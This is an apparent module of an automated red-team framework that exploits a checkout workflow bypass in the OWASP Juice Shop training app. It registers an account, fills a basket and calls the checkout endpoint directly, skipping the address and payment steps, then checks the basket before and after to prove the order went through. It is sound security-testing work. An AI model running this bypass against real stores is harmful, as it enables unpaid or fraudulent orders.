"""Workflow bypass: checkout completes without the address/payment step (Y-07, item 3).

Juice Shop's UI walks a customer through address, delivery and payment screens before letting
them confirm an order, but `POST /rest/basket/:id/checkout` has no server-side check that any
of those steps actually happened -- it finalizes whatever basket ID it is given. We register
a throwaway account, add a product to the basket (the only real precondition), then call
checkout directly, skipping every other step the UI would normally require.
`WorkflowBypassOracle` does not trust the checkout response alone: it also re-reads the
basket before and after. A non-empty basket that becomes empty, alongside an order
confirmation, is the final-state proof that a real order was completed -- not merely a 200.

`juice_auth.login` discards the basket ID, so `_login_with_basket` re-parses the same login
response for `authentication.bid` as well as the token (same approach as `bola.py` and
`param_tampering.py`, kept local rather than imported so each engine stays self-contained).
"""

import json

from red.adapters.http import HttpResult, HttpTool
from red.domains.web.juice_auth import LAB_PASSWORD, LOGIN_PATH, register
from red.lab import JUICE_SHOP
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, Proof, Verdict, VerifiedFinding
from red.verify.oracles.oob import new_token
from red.verify.oracles.workflow_bypass import WorkflowBypassOracle

PRODUCTS_PATH = "/rest/products/search"
BASKET_ITEMS_PATH = "/api/BasketItems"
BASKET_PATH = "/rest/basket/{id}"
CHECKOUT_PATH = "/rest/basket/{id}/checkout"
ADD_QUANTITY = 1


def _login_with_basket(
    http: HttpTool, base_url: str, email: str, password: str = LAB_PASSWORD,
) -> tuple[str | None, int | None]:
    """Like `juice_auth.login`, but also returns the account's own basket ID (`authentication.bid`)."""
    result = http.request("POST", base_url.rstrip("/") + LOGIN_PATH, json={"email": email, "password": password})
    if result.status != 200:
        return None, None
    try:
        auth = json.loads(result.text)["authentication"]
        token, bid = auth["token"], auth["bid"]
    except (ValueError, KeyError, TypeError):
        return None, None
    if not (isinstance(token, str) and token) or not isinstance(bid, int):
        return None, None
    return token, bid


def _first_product(http: HttpTool, base_url: str) -> int | None:
    """The first product ID from the product search, or None if unavailable."""
    result = http.request("GET", base_url.rstrip("/") + PRODUCTS_PATH, params={"q": ""})
    if result.status != 200:
        return None
    try:
        product_id = json.loads(result.text)["data"][0]["id"]
    except (ValueError, KeyError, IndexError, TypeError):
        return None
    return product_id if isinstance(product_id, int) else None


def _add_to_basket(
    http: HttpTool, base_url: str, bearer: str, product_id: int, basket_id: int, quantity: int,
) -> HttpResult:
    return http.request(
        "POST", base_url.rstrip("/") + BASKET_ITEMS_PATH,
        json={"ProductId": product_id, "BasketId": basket_id, "quantity": quantity},
        headers={"Authorization": f"Bearer {bearer}"},
    )


def _basket(http: HttpTool, base_url: str, bearer: str, basket_id: int) -> HttpResult:
    path = BASKET_PATH.format(id=basket_id)
    return http.request("GET", base_url.rstrip("/") + path, headers={"Authorization": f"Bearer {bearer}"})


def _checkout(http: HttpTool, base_url: str, bearer: str, basket_id: int) -> HttpResult:
    path = CHECKOUT_PATH.format(id=basket_id)
    return http.request("POST", base_url.rstrip("/") + path, headers={"Authorization": f"Bearer {bearer}"})


def _item_count(result: HttpResult) -> int | None:
    try:
        products = json.loads(result.text)["data"]["Products"]
    except (ValueError, KeyError, TypeError):
        return None
    return len(products) if isinstance(products, list) else None


def _order_confirmation(result: HttpResult) -> str | None:
    try:
        confirmation = json.loads(result.text)["orderConfirmation"]
    except (ValueError, KeyError, TypeError):
        return None
    return confirmation if isinstance(confirmation, str) and confirmation else None


def _candidate(base_url: str) -> Candidate:
    return Candidate(
        domain="business_logic",
        title="Workflow bypass: checkout completes without the address/payment step",
        cwe_id="CWE-841",
        stride_category="Elevation of Privilege",
        mitre_technique_id="T1190",
        target=base_url.rstrip("/") + CHECKOUT_PATH,
        severity="high",
    )


def run(http: HttpTool, *, base_url: str = JUICE_SHOP, email: str | None = None) -> VerifiedFinding | None:
    """Live attempt against a target. Returns a finding only if the oracle verifies it."""
    base = base_url.rstrip("/")
    candidate = _candidate(base)
    email = email or f"bypass-{new_token()}@horusmart.lab"

    def inconclusive(reason: str) -> VerifiedFinding | None:
        proof = Proof(WorkflowBypassOracle.name, "a working account with one item already in its basket", reason)
        return keep(candidate, Verdict.INCONCLUSIVE, proof)

    register(http, base, email)
    token, bid = _login_with_basket(http, base, email)
    if token is None or bid is None:
        return inconclusive(f"login failed for {email}")
    product_id = _first_product(http, base)
    if product_id is None:
        return inconclusive("no product was found to add to the basket")
    add_result = _add_to_basket(http, base, token, product_id, bid, ADD_QUANTITY)
    if add_result.status not in (200, 201):
        return inconclusive("could not add a product to the basket")

    before = _basket(http, base, token, bid)
    checkout_result = _checkout(http, base, token, bid)  # no address/payment step was ever called
    after = _basket(http, base, token, bid)

    verdict, proof = WorkflowBypassOracle(
        before, checkout_result, after,
        extract_item_count=_item_count, extract_confirmation=_order_confirmation,
        requests=[
            {"method": "GET", "path": BASKET_PATH.format(id=bid), "note": "basket before checkout (has the item)"},
            {"method": "POST", "path": CHECKOUT_PATH.format(id=bid), "note": "checkout, address/payment skipped"},
            {"method": "GET", "path": BASKET_PATH.format(id=bid), "note": "basket after checkout"},
        ],
    ).judge()
    return keep(candidate, verdict, proof)
